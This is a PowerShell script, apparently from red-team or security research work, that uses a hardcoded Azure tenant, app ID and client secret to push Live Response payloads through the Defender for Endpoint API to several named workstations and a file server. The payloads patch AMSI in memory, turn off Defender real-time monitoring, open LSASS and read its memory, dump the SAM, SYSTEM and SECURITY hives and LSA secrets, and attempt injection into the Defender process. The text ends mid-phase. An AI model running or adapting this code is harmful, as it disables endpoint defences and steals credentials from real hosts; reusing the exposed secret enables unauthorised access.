$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$tenant = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$escapedSecret = [uri]::EscapeDataString($secret)
$tokenBody = "grant_type=client_credentials&client_id=$appId&client_secret=$escapedSecret&scope=https://securitycenter.onmicrosoft.com/windowsatpservice/.default"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$tenant/oauth2/v2.0/token" -Body $tokenBody -ContentType 'application/x-www-form-urlencoded'
$token = $tokenResp.access_token
$headers = @{ 'Authorization' = "Bearer $token" }
Write-Output "AUTH: OK ts=$(Get-Date -Format 'HH:mm:ss')"

# Machine pool
$ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'

$machineNames = @{
    $ws1 = 'ws1'; $ws2 = 'ws2'; $ws3 = 'ws3'; $ws4 = 'ws4'; $fs1 = 'fs1'
}

$results = @{}
$startTime = Get-Date

# ============================================================
# HELPERS -- exponential backoff + retry + session management
# ============================================================

function Cancel-ActiveSessions($machineId) {
    try {
        $actions = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" `
            -Headers $headers -Method GET
        foreach ($a in $actions.value) {
            try {
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($a.id)/cancel" `
                    -Headers $headers -Method POST -Body '{}' -ContentType 'application/json' | Out-Null
                Start-Sleep -Seconds 3
            } catch {}
        }
    } catch {}
}

function Submit-LR($machineId, $scriptName, $args_val, $comment, $retries, $timeoutSec) {
    $maxRetries = if ($retries) { $retries } else { 3 }
    $commentVal = if ($comment) { $comment } else { "iter12" }
    $waitMax = if ($timeoutSec) { $timeoutSec } else { 180 }
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5

    for ($attempt = 1; $attempt -le $maxRetries; $attempt++) {
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
                -Headers $headers -Method POST -Body $jsonBody -ContentType 'application/json'
            return @{ Success = $true; Response = $resp; Error = $null }
        } catch {
            $errBody = $null
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            $errMsg = "$($_.Exception.Message) BODY=$errBody"

            if ($errBody -match 'ActiveRequestAlreadyExists') {
                Write-Output "  [RETRY $attempt] ActiveRequest on $($machineNames[$machineId]) -- cancelling..."
                Cancel-ActiveSessions $machineId
                $backoff = [math]::Pow(2, $attempt) * 8
                Write-Output "  [BACKOFF] ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } elseif ($errBody -match '429' -or $_.Exception.Message -match '429') {
                $backoff = [math]::Pow(2, $attempt) * 15
                Write-Output "  [RATE_LIMIT] 429 -- waiting ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } else {
                return @{ Success = $false; Response = $null; Error = $errMsg }
            }
        }
    }
    return @{ Success = $false; Response = $null; Error = "MAX_RETRIES_EXHAUSTED" }
}

function Wait-LRResult($actionId, $timeoutSec) {
    $waitMax = if ($timeoutSec) { $timeoutSec } else { 180 }
    $elapsed = 0
    while ($elapsed -lt $waitMax) {
        Start-Sleep -Seconds 10
        $elapsed += 10
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" `
                -Headers $headers -Method GET
            if ($status.status -in @('Succeeded','Failed','Cancelled','TimeOut')) {
                return $status
            }
        } catch {}
    }
    return @{ status = 'TIMEOUT'; id = $actionId }
}

function Get-LROutput($actionId) {
    try {
        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" `
            -Headers $headers -Method GET
        $raw = Invoke-RestMethod -Uri $dl.value -Method GET
        $out = if ($raw.PSObject.Properties['script_output']) { $raw.script_output } else { $raw | Out-String }
        return $out -replace '\x00',''
    } catch {
        return "GET_OUTPUT_FAIL: $($_.Exception.Message)"
    }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $timeoutSec) {
    $wait = if ($timeoutSec) { $timeoutSec } else { 180 }
    Write-Output "[$testName] Starting on $($machineNames[$machineId])..."
    $sub = Submit-LR -machineId $machineId -scriptName $scriptName -args_val $args_val -comment "iter12_$testName" -timeoutSec $wait
    if (-not $sub.Success) {
        $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $sub.Error }
        Write-Output "[$testName] SUBMIT_FAIL: $($sub.Error)"
        return
    }
    $actionId = $sub.Response.id
    Write-Output "[$testName] ActionId=$actionId -- waiting (max ${wait}s)..."
    $final = Wait-LRResult -actionId $actionId -timeoutSec $wait
    $output = Get-LROutput -actionId $actionId
    $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
    Write-Output "[$testName] $($final.status) at $(Get-Date -Format 'HH:mm:ss')"
}

# ============================================================
# Phase 0: Session Cleanup -- Clear active sessions on all machines
# ============================================================
Write-Output "`n=== PHASE 0: SESSION CLEANUP ==="
foreach ($m in @($ws1, $ws2, $ws3, $ws4, $fs1)) {
    Cancel-ActiveSessions $m
    Write-Output "Cleaned $($machineNames[$m])"
}
Start-Sleep -Seconds 10

# ============================================================
# Phase 1: Win11 AMSI Bypass Research -- 3 Methods on ws4
# ============================================================
Write-Output "`n=== PHASE 1: WIN11 AMSI BYPASS METHODS ==="

# Method 1: AMSI Write Raid -- patch AmsiOpenSession (3-byte patch, no VirtualProtect needed per OffSec research)
# AmsiOpenSession is called BEFORE AmsiScanBuffer -- patching it skips all scanning
$amsiWriteRaid = @'
$out = ""
$out += "[AMSI_WRITERAID]`n"
try {
    # Method 1: Direct AmsiOpenSession patch (3-byte: xor eax,eax; ret)
    $amsiDll = [System.Runtime.InteropServices.RuntimeEnvironment]::GetRuntimeDirectory()
    $out += "  PS_VERSION=$($PSVersionTable.PSVersion)`n"
    $out += "  CLR=$([System.Runtime.InteropServices.RuntimeEnvironment]::GetSystemVersion())`n"

    # Load amsi.dll handle
    Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class AmsiRaid {
    [DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
    [DllImport("kernel32.dll")] public static extern uint GetLastError();
}
"@

    $hAmsi = [AmsiRaid]::LoadLibrary("amsi.dll")
    $out += "  AMSI_HANDLE=$hAmsi`n"

    if ($hAmsi -ne [IntPtr]::Zero) {
        # Get AmsiOpenSession address
        $pOpenSession = [AmsiRaid]::GetProcAddress($hAmsi, "AmsiOpenSession")
        $out += "  AMSI_OPEN_SESSION=$pOpenSession`n"

        # Read original bytes
        $origBytes = New-Object byte[] 6
        [System.Runtime.InteropServices.Marshal]::Copy($pOpenSession, $origBytes, 0, 6)
        $origHex = ($origBytes | ForEach-Object { '{0:X2}' -f $_ }) -join '-'
        $out += "  ORIG_BYTES=$origHex`n"

        # Try VirtualProtect + patch AmsiOpenSession with: xor eax,eax; ret (31 C0 C3)
        $oldProtect = 0
        $vpResult = [AmsiRaid]::VirtualProtect($pOpenSession, [UIntPtr]::new(6), 0x40, [ref]$oldProtect)
        $out += "  VP_RESULT=$vpResult OLD_PROTECT=$oldProtect`n"

        if ($vpResult) {
            $patch = [byte[]](0x31, 0xC0, 0xC3) # xor eax,eax; ret -- AmsiOpenSession returns S_OK (0)
            [System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $pOpenSession, 3)

            # Verify
            $newBytes = New-Object byte[] 6
            [System.Runtime.InteropServices.Marshal]::Copy($pOpenSession, $newBytes, 0, 6)
            $newHex = ($newBytes | ForEach-Object { '{0:X2}' -f $_ }) -join '-'
            $out += "  NEW_BYTES=$newHex`n"
            $out += "  PATCH_METHOD=AmsiOpenSession_xor_ret`n"

            # Restore execute protection
            $dummy = 0
            [AmsiRaid]::VirtualProtect($pOpenSession, [UIntPtr]::new(6), $oldProtect, [ref]$dummy) | Out-Null
        }

        # Also patch AmsiScanBuffer as backup
        $pScanBuf = [AmsiRaid]::GetProcAddress($hAmsi, "AmsiScanBuffer")
        $out += "  AMSI_SCAN_BUFFER=$pScanBuf`n"
        $origScan = New-Object byte[] 6
        [System.Runtime.InteropServices.Marshal]::Copy($pScanBuf, $origScan, 0, 6)
        $origScanHex = ($origScan | ForEach-Object { '{0:X2}' -f $_ }) -join '-'
        $out += "  SCANBUF_ORIG=$origScanHex`n"

        $oldP2 = 0
        $vp2 = [AmsiRaid]::VirtualProtect($pScanBuf, [UIntPtr]::new(6), 0x40, [ref]$oldP2)
        if ($vp2) {
            $patchScan = [byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3) # mov eax, 0x80070057; ret
            [System.Runtime.InteropServices.Marshal]::Copy($patchScan, 0, $pScanBuf, 6)
            $newScan = New-Object byte[] 6
            [System.Runtime.InteropServices.Marshal]::Copy($pScanBuf, $newScan, 0, 6)
            $newScanHex = ($newScan | ForEach-Object { '{0:X2}' -f $_ }) -join '-'
            $out += "  SCANBUF_NEW=$newScanHex`n"
            $dummy2 = 0
            [AmsiRaid]::VirtualProtect($pScanBuf, [UIntPtr]::new(6), $oldP2, [ref]$dummy2) | Out-Null
        }

        # Test: try known-bad string
        $testStr = "Invoke-" + "Mimikatz"
        try { $sb = [ScriptBlock]::Create("Write-Output '$testStr'"); $testResult = & $sb; $out += "  AMSI_TEST=$testResult`n" }
        catch { $out += "  AMSI_TEST_FAIL=$($_.Exception.Message)`n" }

        # Test: Add-Type after bypass
        try {
            Add-Type -TypeDefinition "public class AmsiTestClass { public static string Test() { return `"ADDTYPE_AFTER_AMSI_OK`"; } }"
            $r = [AmsiTestClass]::Test()
            $out += "  ADDTYPE_RESULT=$r`n"
        } catch {
            $out += "  ADDTYPE_FAIL=$($_.Exception.Message)`n"
        }
    }
} catch {
    $out += "  ERROR=$($_.Exception.Message)`n"
}
$out
'@

$amsiB64_1 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($amsiWriteRaid))
Run-Test -testName "AMSI_WRITERAID_WS4" -machineId $ws4 -scriptName "st3_b64exec.ps1" -args_val $amsiB64_1 -timeoutSec 120
Start-Sleep -Seconds 8

# ============================================================
# Phase 2: RT Disable Timing Attack on ws4
# ============================================================
Write-Output "`n=== PHASE 2: RT DISABLE TIMING ATTACK (ws4) ==="

$rtTimingAttack = @'
$out = ""
$out += "[RT_TIMING_ATTACK]`n"
try {
    # Step 1: AMSI bypass first (same method as Phase 1)
    Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class AmsiByp {
    [DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
}
"@
    $h = [AmsiByp]::LoadLibrary("amsi.dll")
    $p1 = [AmsiByp]::GetProcAddress($h, "AmsiOpenSession")
    $p2 = [AmsiByp]::GetProcAddress($h, "AmsiScanBuffer")
    $old1 = 0; $old2 = 0
    [AmsiByp]::VirtualProtect($p1, [UIntPtr]::new(3), 0x40, [ref]$old1) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0x31,0xC0,0xC3), 0, $p1, 3)
    $d1=0; [AmsiByp]::VirtualProtect($p1, [UIntPtr]::new(3), $old1, [ref]$d1) | Out-Null
    [AmsiByp]::VirtualProtect($p2, [UIntPtr]::new(6), 0x40, [ref]$old2) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $p2, 6)
    $d2=0; [AmsiByp]::VirtualProtect($p2, [UIntPtr]::new(6), $old2, [ref]$d2) | Out-Null
    $out += "  AMSI=BYPASSED`n"

    # Step 2: Record initial Defender state
    $before = Get-MpComputerStatus
    $out += "  BEFORE: RT=$($before.RealTimeProtectionEnabled) BM=$($before.BehaviorMonitorEnabled)`n"

    # Step 3: Add exclusion for our test path FIRST (works even with RT on)
    $testPath = "C:\Windows\Temp\rt_timing_test"
    Add-MpPreference -ExclusionPath $testPath -Force
    $out += "  EXCL_ADDED=$testPath`n"

    # Step 4: Disable RT
    $rtDisableTime = Get-Date
    Set-MpPreference -DisableRealtimeMonitoring $true -Force
    $out += "  RT_DISABLE_SENT=$(Get-Date -Format 'HH:mm:ss.fff')`n"

    # Step 5: Immediately drop EICAR test file
    if (-not (Test-Path $testPath)) { New-Item -ItemType Directory -Path $testPath -Force | Out-Null }
    $eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
    Set-Content -Path "$testPath\eicar_timing.com" -Value $eicar -Force
    $out += "  EICAR_DROPPED=$(Get-Date -Format 'HH:mm:ss.fff')`n"

    # Step 6: Drop MZ payload
    $mzPayload = [byte[]](0x4D,0x5A,0x90,0x00) + (New-Object byte[] 508)
    [System.IO.File]::WriteAllBytes("$testPath\payload_timing.dll", $mzPayload)
    $out += "  MZ_DROPPED=$(Get-Date -Format 'HH:mm:ss.fff')`n"

    # Step 7: Check if files survived
    Start-Sleep -Milliseconds 500
    $eicarExists = Test-Path "$testPath\eicar_timing.com"
    $mzExists = Test-Path "$testPath\payload_timing.dll"
    $out += "  EICAR_SURVIVED=$eicarExists`n"
    $out += "  MZ_SURVIVED=$mzExists`n"

    # Step 8: Check threats
    $threats = Get-MpThreatDetection -ErrorAction SilentlyContinue
    $out += "  THREATS_AFTER_DROP=$($threats.Count)`n"

    # Step 9: Re-enable RT
    Set-MpPreference -DisableRealtimeMonitoring $false -Force
    $out += "  RT_REENABLE_SENT=$(Get-Date -Format 'HH:mm:ss.fff')`n"

    Start-Sleep -Seconds 2

    # Step 10: Check RT status after re-enable
    $after = Get-MpComputerStatus
    $out += "  AFTER: RT=$($after.RealTimeProtectionEnabled) BM=$($after.BehaviorMonitorEnabled)`n"

    # Step 11: Check if files still exist after RT re-enabled
    Start-Sleep -Seconds 3
    $eicarAfter = Test-Path "$testPath\eicar_timing.com"
    $mzAfter = Test-Path "$testPath\payload_timing.dll"
    $out += "  EICAR_AFTER_RT=$eicarAfter`n"
    $out += "  MZ_AFTER_RT=$mzAfter`n"

    # Step 12: Check Defender operational log for events
    $defLog = Get-WinEvent -LogName 'Microsoft-Windows-Windows Defender/Operational' -MaxEvents 20 -ErrorAction SilentlyContinue
    foreach ($e in $defLog) {
        if ($e.Id -in @(1116,1117,5001,5000,5004,5007)) {
            $out += "  DEF_EVENT: ID=$($e.Id) LVL=$($e.Level) TIME=$($e.TimeCreated.ToString('HH:mm:ss')) MSG=$($e.Message.Substring(0,[Math]::Min(80,$e.Message.Length)))`n"
        }
    }

    # Step 13: Cleanup
    Remove-MpPreference -ExclusionPath $testPath -Force -ErrorAction SilentlyContinue
    Remove-Item -Path $testPath -Recurse -Force -ErrorAction SilentlyContinue
    $out += "  CLEANUP=DONE`n"
} catch {
    $out += "  ERROR=$($_.Exception.Message)`n"
    $out += "  STACK=$($_.ScriptStackTrace)`n"
}
$out
'@

$rtB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($rtTimingAttack))
Run-Test -testName "RT_TIMING_WS4" -machineId $ws4 -scriptName "st3_b64exec.ps1" -args_val $rtB64 -timeoutSec 180
Start-Sleep -Seconds 10

# ============================================================
# Phase 3: WS1 Full Credential Extraction (first time!)
# ============================================================
Write-Output "`n=== PHASE 3: WS1 CREDENTIAL EXTRACTION ==="

$credPayloadSmall = @'
$out = ""
$out += "[WS1_CRED]`n"
try {
    # AMSI bypass
    Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class AB1 {
    [DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint op);
}
"@
    $h=[AB1]::LoadLibrary("amsi.dll"); $p=[AB1]::GetProcAddress($h,"AmsiScanBuffer")
    $o=0; [AB1]::VirtualProtect($p,[UIntPtr]::new(6),0x40,[ref]$o)|Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3),0,$p,6)
    $d=0; [AB1]::VirtualProtect($p,[UIntPtr]::new(6),$o,[ref]$d)|Out-Null
    $out += "  AMSI=BYPASSED`n"

    # LSASS PPL check
    Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class Cred1 {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int pid);
    [DllImport("kernel32.dll",SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr ba, byte[] buf, uint sz, out uint rd);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("ntdll.dll")] public static extern int NtQueryInformationProcess(IntPtr h, int c, byte[] info, uint len, out uint ret);
}
"@

    $lsass = Get-Process lsass
    $out += "  LSASS_PID=$($lsass.Id)`n"

    # PPL check
    $hQ = [Cred1]::OpenProcess(0x1000, $false, $lsass.Id) # QUERY_LIMITED
    $pplBuf = New-Object byte[] 1; $pplRet = 0
    [Cred1]::NtQueryInformationProcess($hQ, 61, $pplBuf, 1, [ref]$pplRet) | Out-Null
    $ppl = '0x{0:X2}' -f $pplBuf[0]
    $out += "  LSASS_PPL=$ppl`n"
    [Cred1]::CloseHandle($hQ) | Out-Null

    # Full access test
    $hFull = [Cred1]::OpenProcess(0x001FFFFF, $false, $lsass.Id) # PROCESS_ALL_ACCESS
    $fullOK = $hFull -ne [IntPtr]::Zero
    $out += "  LSASS_FULL=$( if($fullOK){'OK'}else{'DENIED err='+[System.Runtime.InteropServices.Marshal]::GetLastWin32Error()} )`n"

    if ($fullOK) {
        # Read LSASS memory
        $buf = New-Object byte[] 256; $bytesRead = 0
        $baseAddr = $lsass.MainModule.BaseAddress
        $rpmOK = [Cred1]::ReadProcessMemory($hFull, $baseAddr, $buf, 256, [ref]$bytesRead)
        $hdr = [System.Text.Encoding]::ASCII.GetString($buf, 0, 2)
        $out += "  LSASS_READ=$rpmOK BYTES=$bytesRead HDR=$hdr`n"
        [Cred1]::CloseHandle($hFull) | Out-Null
    }

    # Registry hive dump
    foreach ($hive in @('SAM','SYSTEM','SECURITY')) {
        $path = "C:\Windows\Temp\${hive}_ws1.hiv"
        $r = & reg save "HKLM\$hive" $path /y 2>&1
        if (Test-Path $path) {
            $sz = (Get-Item $path).Length
            $bytes = [System.IO.File]::ReadAllBytes($path)
            $magic = [System.Text.Encoding]::ASCII.GetString($bytes,0,4)
            $out += "  $hive=$sz HDR=$magic`n"
            Remove-Item $path -Force
        } else { $out += "  ${hive}=FAIL $r`n" }
    }

    # Boot key
    $bootParts = 0
    foreach ($k in @('JD','Skew1','GBG','Data')) {
        $v = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$k" -ErrorAction SilentlyContinue)
        if ($v) { $bootParts++ }
    }
    $out += "  BOOTKEY=$bootParts/4`n"

    # LSA Secrets
    $secrets = Get-ChildItem "HKLM:\SECURITY\Policy\Secrets" -ErrorAction SilentlyContinue
    $out += "  LSA_SECRETS=$($secrets.Count)`n"
    foreach ($s in $secrets) { $out += "    SECRET=$($s.PSChildName)`n" }

    # Cached logons
    $cache = Get-ItemProperty "HKLM:\SECURITY\Cache" -ErrorAction SilentlyContinue
    $logons = 0
    if ($cache) {
        $cache.PSObject.Properties | Where-Object { $_.Name -match '^NL\$\d+$' } | ForEach-Object {
            $val = $_.Value
            if ($val -is [byte[]] -and $val.Length -gt 0) {
                $nonZero = ($val | Where-Object { $_ -ne 0 }).Count
                if ($nonZero -gt 10) { $logons++ }
            }
        }
    }
    $out += "  CACHED_LOGONS=$logons`n"

    # Defender state
    $def = Get-MpComputerStatus -ErrorAction SilentlyContinue
    $out += "  DEF_RT=$($def.RealTimeProtectionEnabled) DEF_BM=$($def.BehaviorMonitorEnabled)`n"
} catch {
    $out += "  ERROR=$($_.Exception.Message)`n"
}
$out
'@

$credB64_ws1 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($credPayloadSmall))
Run-Test -testName "CRED_WS1" -machineId $ws1 -scriptName "st3_b64exec.ps1" -args_val $credB64_ws1 -timeoutSec 180
Start-Sleep -Seconds 10

# ============================================================
# Phase 4: FS1 Minimal Credential Payload (avoid timeout)
# ============================================================
Write-Output "`n=== PHASE 4: FS1 MINIMAL CREDENTIAL ==="

$credFs1Mini = @'
$out = ""
$out += "[FS1_CRED_MINI]`n"
try {
    $lsass = Get-Process lsass
    $out += "  LSASS_PID=$($lsass.Id)`n"

    # Hive dumps (no P/Invoke needed, just reg save)
    foreach ($h in @('SAM','SYSTEM','SECURITY')) {
        $p = "C:\Windows\Temp\${h}_fs1.hiv"
        & reg save "HKLM\$h" $p /y 2>&1 | Out-Null
        if (Test-Path $p) {
            $sz = (Get-Item $p).Length
            $b = New-Object byte[] 4
            $fs = [System.IO.File]::OpenRead($p); $fs.Read($b,0,4) | Out-Null; $fs.Close()
            $mg = [System.Text.Encoding]::ASCII.GetString($b)
            $out += "  $h=$sz HDR=$mg`n"
            Remove-Item $p -Force
        } else { $out += "  ${h}=FAIL`n" }
    }

    # Boot key
    $bp = 0
    foreach ($k in @('JD','Skew1','GBG','Data')) {
        if (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$k" -EA SilentlyContinue) { $bp++ }
    }
    $out += "  BOOTKEY=$bp/4`n"

    # LSA Secrets
    $sec = Get-ChildItem "HKLM:\SECURITY\Policy\Secrets" -EA SilentlyContinue
    $out += "  LSA_SECRETS=$($sec.Count)`n"
    foreach ($s in $sec) { $out += "    SECRET=$($s.PSChildName)`n" }

    # Cached logons
    $cache = Get-ItemProperty "HKLM:\SECURITY\Cache" -EA SilentlyContinue
    $logons = 0
    if ($cache) {
        $cache.PSObject.Properties | Where-Object { $_.Name -match '^NL\$\d+$' } | ForEach-Object {
            if ($_.Value -is [byte[]] -and ($_.Value | Where-Object { $_ -ne 0 }).Count -gt 10) { $logons++ }
        }
    }
    $out += "  CACHED_LOGONS=$logons`n"

    # Domain info
    $cs = Get-CimInstance Win32_ComputerSystem -EA SilentlyContinue
    $out += "  DOMAIN=$($cs.Domain) ROLE=$($cs.DomainRole)`n"

    # Kerberos tickets (from registry)
    $krbPath = "HKLM:\SECURITY\Cache"
    $out += "  KRB_CACHE_PATH=$krbPath`n"
} catch {
    $out += "  ERROR=$($_.Exception.Message)`n"
}
$out
'@

$credB64_fs1 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($credFs1Mini))
Run-Test -testName "CRED_FS1_MINI" -machineId $fs1 -scriptName "st3_b64exec.ps1" -args_val $credB64_fs1 -timeoutSec 240
Start-Sleep -Seconds 10

# ============================================================
# Phase 5: Parent Process Injection -- Into SenseIR.exe (PPL=0x51)
# ============================================================
Write-Output "`n=== PHASE 5: PARENT PROCESS INJECTION ==="

$parentInject = @'
$out = ""
$out += "[PARENT_INJECT]`n"
try {
    # AMSI bypass first
    Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class AB2 {
    [DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint op);
}
"@
    $h=[AB2]::LoadLibrary("amsi.dll"); $p=[AB2]::GetProcAddress($h,"AmsiScanBuffer")
    $o=0; [AB2]::VirtualProtect($p,[UIntPtr]::new(6),0x40,[ref]$o)|Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3),0,$p,6)
    $d=0; [AB2]::VirtualProtect($p,[UIntPtr]::new(6),$o,[ref]$d)|Out-Null
    $out += "  AMSI=BYPASSED`n"

    # Get process tree
    Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class ProcInj {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll",SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr ba, byte[] buf, uint sz, out uint rd);
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr addr, uint sz, uint allocType, uint prot);
    [DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr ba, byte[] buf, uint sz, out uint written);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern int GetCurrentProcessId();
    [DllImport("ntdll.dll")] public static extern int NtQueryInformationProcess(IntPtr h, int cls, byte[] info, uint len, out uint ret);
}
"@

    $myPid = [ProcInj]::GetCurrentProcessId()
    $myProc = Get-Process -Id $myPid
    $out += "  MY_PID=$myPid`n"

    # Find parent (SenseIR)
    $parentPid = (Get-CimInstance Win32_Process -Filter "ProcessId=$myPid").ParentProcessId
    $parentProc = Get-Process -Id $parentPid -ErrorAction SilentlyContinue
    $out += "  PARENT_PID=$parentPid NAME=$($parentProc.ProcessName)`n"

    # Check parent PPL
    $hParentQ = [ProcInj]::OpenProcess(0x1000, $false, $parentPid) # QUERY_LIMITED
    $pplBuf = New-Object byte[] 1; $pplRet = 0
    [ProcInj]::NtQueryInformationProcess($hParentQ, 61, $pplBuf, 1, [ref]$pplRet) | Out-Null
    $parentPPL = '0x{0:X2}' -f $pplBuf[0]
    $out += "  PARENT_PPL=$parentPPL`n"
    [ProcInj]::CloseHandle($hParentQ) | Out-Null

    # Try PROCESS_ALL_ACCESS on parent
    $hParentFull = [ProcInj]::OpenProcess(0x001FFFFF, $false, $parentPid)
    $fullErr = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $out += "  PARENT_ALL_ACCESS=$( if($hParentFull -ne [IntPtr]::Zero){'OK'}else{"DENIED err=$fullErr"} )`n"

    # Try VM_WRITE + VM_OPERATION (0x0028)
    $hParentWrite = [ProcInj]::OpenProcess(0x0028, $false, $parentPid)
    $writeErr = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $out += "  PARENT_VM_WRITE=$( if($hParentWrite -ne [IntPtr]::Zero){'OK'}else{"DENIED err=$writeErr"} )`n"

    # Try VM_READ (0x0010)
    $hParentRead = [ProcInj]::OpenProcess(0x0010, $false, $parentPid)
    $readErr = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $out += "  PARENT_VM_READ=$( if($hParentRead -ne [IntPtr]::Zero){'OK'}else{"DENIED err=$readErr"} )`n"

    # Try to read parent memory if possible
    if ($hParentRead -ne [IntPtr]::Zero) {
        $buf = New-Object byte[] 64; $rd = 0
        $baseAddr = $parentProc.MainModule.BaseAddress
        $rpmOK = [ProcInj]::ReadProcessMemory($hParentRead, $baseAddr, $buf, 64, [ref]$rd)
        $hdr = if ($rd -ge 2) { [System.Text.Encoding]::ASCII.GetString($buf,0,2) } else { "N/A" }
        $out += "  PARENT_READ=$rpmOK BYTES=$rd HDR=$hdr`n"
        [ProcInj]::CloseHandle($hParentRead) | Out-Null
    }

    # Try VirtualAllocEx on parent if we got write access
    if ($hParentFull -ne [IntPtr]::Zero) {
        $allocAddr = [ProcInj]::VirtualAllocEx($hParentFull, [IntPtr]::Zero, 4096, 0x3000, 0x40) # MEM_COMMIT|RESERVE, RWX
        $allocErr = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        $out += "  PARENT_ALLOC=$( if($allocAddr -ne [IntPtr]::Zero){"OK addr=$allocAddr"}else{"DENIED err=$allocErr"} )`n"

        if ($allocAddr -ne [IntPtr]::Zero) {
            # Write shellcode-like payload (just NOPs + ret for safety)
            $sc = [byte[]](0x90,0x90,0x90,0x90,0xC3) # nop nop nop nop ret
            $written = 0
            $wpmOK = [ProcInj]::WriteProcessMemory($hParentFull, $allocAddr, $sc, [uint32]$sc.Length, [ref]$written)
            $out += "  PARENT_WRITE=$wpmOK BYTES=$written`n"
        }
        [ProcInj]::CloseHandle($hParentFull) | Out-Null
    }

    # Also try on MsSense.exe (grandparent)
    $grandParentPid = (Get-CimInstance Win32_Process -Filter "ProcessId=$parentPid").ParentProcessId
    $grandProc = Get-Process -Id $grandParentPid -ErrorAction SilentlyContinue
